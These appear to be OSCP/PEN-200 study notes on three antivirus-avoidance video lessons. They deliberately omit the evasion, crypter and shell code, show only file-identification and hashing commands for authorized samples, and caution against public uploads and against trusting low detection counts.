### PWK-130 — Antivirus Avoidance — Detection Testing and Limits

**Search tags:** #oscp/clip/pwk-130 #oscp/bok/antivirus-evasion #oscp/antivirus-avoidance [Summary commands](130%20-%20Antivirus%20Avoidance%20%E2%80%94%20Detection%20Testing%20and%20Limits.md#commands) · Detailed lesson

**BOK alignment:** Supporting conceptual material; historical evasion steps are not exam instructions.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The video uses obsolete `msfpayload`/`msfencode` evasion steps and public VirusTotal uploads; those commands are not reproduced. For a defensive lab, record a sample's file identity before sending it to an approved scanner:

```bash
file ./authorized-sample.bin
sha256sum ./authorized-sample.bin
```

Do not upload client or private assessment samples to public services without explicit authorization. A hash and scan report document one sample at one time; they do not show that it is safe or undetected elsewhere.


<a id="pwk-131"></a>
### PWK-131 — Antivirus Avoidance — Packing and Crypter Detection Results

**Search tags:** #oscp/clip/pwk-131 #oscp/bok/antivirus-evasion #oscp/packers-and-crypters [Summary commands](131%20-%20Antivirus%20Avoidance%20%E2%80%94%20Packing%20and%20Crypter%20Detection%20Results.md#commands) · Detailed lesson

**BOK alignment:** Supporting conceptual material; historical evasion steps are not exam instructions.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The video demonstrates a crypter workflow; operational packing/evasion commands are not included. For defensive file identification in an approved lab:

```bash
file ./authorized-sample.exe
sha256sum ./authorized-sample.exe
```

Record the exact hash with a dated report from an approved scanner. Do not upload private samples publicly; a lower detection count does not prove safety or exam permission.


<a id="pwk-132"></a>
### PWK-132 — Antivirus Avoidance — Custom Payload Detection Limits

**Search tags:** #oscp/clip/pwk-132 #oscp/bok/antivirus-evasion #oscp/custom-tools [Summary commands](132%20-%20Antivirus%20Avoidance%20%E2%80%94%20Custom%20Payload%20Detection%20Limits.md#commands) · Detailed lesson

**BOK alignment:** Supporting conceptual material; historical evasion steps are not exam instructions.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip's reverse-shell and command-execution bind-shell code is not reproduced; it opens remote command execution and is not an exam command. For defensive identification of an approved sample:

```bash
file ./authorized-sample.exe
sha256sum ./authorized-sample.exe
```

Analyze only in an isolated, approved lab. A low scanner count does not establish safety; do not upload private files publicly without explicit authorization.


## References

- [OffSec OSCP+ Body of Knowledge](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge), updated 2026-04-23.
- [OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide), updated 2026-11-30.
- [Obsidian Tags](https://obsidian.md/help/tags) and [Obsidian Search](https://obsidian.md/help/Plugins/Search).
- BOK Objective Study Guide.

[← Course Outro](148%20-%20Course%20Outro%20%E2%80%94%20Assessment%20Closure%20and%20Reporting.md) · [↑ Summary index](README.md) · [Docs home](../README.md)
